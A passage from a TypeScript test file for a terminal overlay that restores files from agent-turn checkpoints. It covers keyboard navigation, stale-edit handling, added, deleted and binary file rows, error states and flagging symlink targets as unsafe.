    await act(async () => {
      view.stdin.write("\u001b[C");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Restore 1 file]"));
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("File changed after preview") && f.includes("press r"));
    expect(fs.readFileSync(path.join(repo, "b.txt"), "utf8")).toBe("stale-edit\n");
    expect(onClose).not.toHaveBeenCalled();

    // Refresh with r -> a.txt is still proven [x], b.txt is now unselected [ ] (Modified after turn ended)
    await act(async () => {
      view.stdin.write("r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[x] MOD a.txt") && f.includes("[ ] MOD b.txt"));

    // Confirm restoring a.txt -> succeeds and closes
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Cancel]  Restore 1 file"));
    await act(async () => {
      view.stdin.write("\u001b[C");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Restore 1 file]"));
    await act(async () => {
      view.stdin.write("\r");
    });
    await vi.waitFor(() => expect(onClose).toHaveBeenCalledTimes(1));
    expect(onComplete).toHaveBeenCalledWith(expect.stringMatching(/Restored 1 local file/));
    expect(fs.readFileSync(path.join(repo, "a.txt"), "utf8")).toBe("before-a\n");
    expect(fs.readFileSync(path.join(repo, "b.txt"), "utf8")).toBe("stale-edit\n");
    await view.unmount();
  });

  it("handles list navigation, back/close keys, error states, DEL/ADD/binary/unsafe rows, and empty-selection guard", async () => {
    const { repo, env } = makeRepo();
    const stateDir = mkTmp("sgy-restore-ui-edges-");
    const svc = createCheckpointService({ isEnabled: () => true, stateDir, env });
    const store = new SessionStore();
    const s1 = sid("s-1");
    store.upsertSession(createSessionState(s1, absPath(repo)));
    store.setActiveSession(s1);

    fs.writeFileSync(path.join(repo, "bin.dat"), Buffer.from([0, 1, 2, 3]));
    fs.writeFileSync(path.join(repo, "gone.txt"), "to-delete\n", "utf8");
    const cap1 = await svc.captureBeforeTurn({
      sessionId: s1,
      turnId: "t-1",
      cwd: repo,
      promptText: "first checkpoint",
    });
    expect(cap1.kind).toBe("captured");
    if (cap1.kind !== "captured") return;

    fs.writeFileSync(path.join(repo, "bin.dat"), Buffer.from([0, 9, 8, 7]));
    fs.unlinkSync(path.join(repo, "gone.txt"));
    fs.writeFileSync(path.join(repo, "added.txt"), "new-file\n", "utf8");
    await svc.recordPostTurnEvidence({
      handle: cap1.handle,
      cwd: repo,
      stopReason: "end_turn",
      toolCalls: [
        {
          toolCallId: "tc-1",
          name: "edit_file",
          title: "Edit",
          kind: "edit",
          status: "completed",
          locations: [],
          diffs: [{ path: "added.txt", oldText: null, newText: "new-file\n" }],
        },
      ],
    });

    const cap2 = await svc.captureBeforeTurn({
      sessionId: s1,
      turnId: "t-2",
      cwd: repo,
      promptText: "second checkpoint",
    });
    expect(cap2.kind).toBe("captured");
    if (cap2.kind !== "captured") return;
    await svc.recordPostTurnEvidence({ handle: cap2.handle, cwd: repo, stopReason: "end_turn", toolCalls: [] });

    const onClose = vi.fn();
    const view = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: svc,
        folder: repo,
        sessionId: s1,
        store,
        columns: 110,
        maxHeightRows: 22,
        instanceId: 20,
        onClose,
      }),
      { columns: 110, rows: 24 },
    );
    await waitForFrame(view.getLastFrame, (f) => f.includes("second checkpoint") && f.includes("first checkpoint"));

    await act(async () => {
      view.stdin.write("\u001b[B");
    });
    await act(async () => {
      view.stdin.write("\u001b[A");
    });
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("Working tree already matches"));

    await act(async () => {
      view.stdin.write("\u001b[D");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("first checkpoint"));

    await act(async () => {
      view.stdin.write("\u001b[B");
    });
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(
      view.getLastFrame,
      (f) => f.includes("DEL added.txt") && f.includes("binary") && f.includes("ADD gone.txt"),
    );

    await act(async () => {
      view.stdin.write("\u001b[B");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("Binary file"));
    await act(async () => {
      view.stdin.write("\u001b[A");
    });
    await act(async () => {
      view.stdin.write(" ");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[ ] DEL added.txt"));
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("Select at least one file with Space"));

    await act(async () => {
      view.stdin.write(" ");
    });
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Cancel]  Restore 1 file"));
    await act(async () => {
      view.stdin.write("\t");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[Restore 1 file]"));
    await pressEsc(view.stdin);
    await waitForFrame(view.getLastFrame, (f) => !f.includes("[Restore 1 file]"));

    await pressEsc(view.stdin);
    await waitForFrame(view.getLastFrame, (f) => f.includes("second checkpoint"));

    await act(async () => {
      view.stdin.write("\u001b[B");
    });
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("DEL added.txt"));
    await act(async () => {
      view.stdin.write("q");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
    await view.unmount();

    const failingSvc: CheckpointService = {
      ...svc,
      listCheckpoints: async () => {
        throw new Error("list failed");
      },
    };
    const errListView = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: failingSvc,
        folder: repo,
        sessionId: s1,
        store,
        columns: 90,
        maxHeightRows: 18,
        instanceId: 21,
        onClose: vi.fn(),
      }),
    );
    await waitForFrame(errListView.getLastFrame, (f) => f.includes("list failed"));
    await errListView.unmount();

    const badPreviewSvc: CheckpointService = {
      ...svc,
      loadCheckpoint: async () => null,
    };
    const errPreviewView = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: badPreviewSvc,
        folder: repo,
        sessionId: s1,
        store,
        columns: 90,
        maxHeightRows: 18,
        instanceId: 22,
        onClose: vi.fn(),
      }),
    );
    await waitForFrame(errPreviewView.getLastFrame, (f) => f.includes("second checkpoint"));
    await act(async () => {
      errPreviewView.stdin.write("\r");
    });
    await waitForFrame(errPreviewView.getLastFrame, (f) => f.includes("Checkpoint not found or already pruned."));
    await errPreviewView.unmount();
  });

  it.runIf(isPosix)("marks symlink targets unsafe and shows reason on Space", async () => {
    const { repo, env } = makeRepo();
    const stateDir = mkTmp("sgy-restore-ui-symlink-");
    const svc = createCheckpointService({ isEnabled: () => true, stateDir, env });
    const store = new SessionStore();
    const s1 = sid("s-1");
    store.upsertSession(createSessionState(s1, absPath(repo)));
    store.setActiveSession(s1);

    const cap = await svc.captureBeforeTurn({
      sessionId: s1,
      turnId: "t-sym",
      cwd: repo,
      promptText: "symlink case",
    });
    expect(cap.kind).toBe("captured");
    if (cap.kind !== "captured") return;
    fs.unlinkSync(path.join(repo, "a.txt"));
    fs.symlinkSync(path.join(repo, "b.txt"), path.join(repo, "a.txt"));

    const view = await renderTty(
      React.createElement(RestoreOverlay, {
        enabled: true,
        checkpointService: svc,
        folder: repo,
        sessionId: s1,
        store,
        columns: 110,
        maxHeightRows: 22,
        instanceId: 23,
        onClose: vi.fn(),
      }),
      { columns: 110, rows: 24 },
    );
    await waitForFrame(view.getLastFrame, (f) => f.includes("symlink case"));
    await act(async () => {
      view.stdin.write("\r");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("[!]") && f.includes("a.txt") && f.includes("unsafe"));
    await act(async () => {
      view.stdin.write(" ");
    });
    await waitForFrame(view.getLastFrame, (f) => f.includes("Target is a symlink"));
    await view.unmount();
  });
});
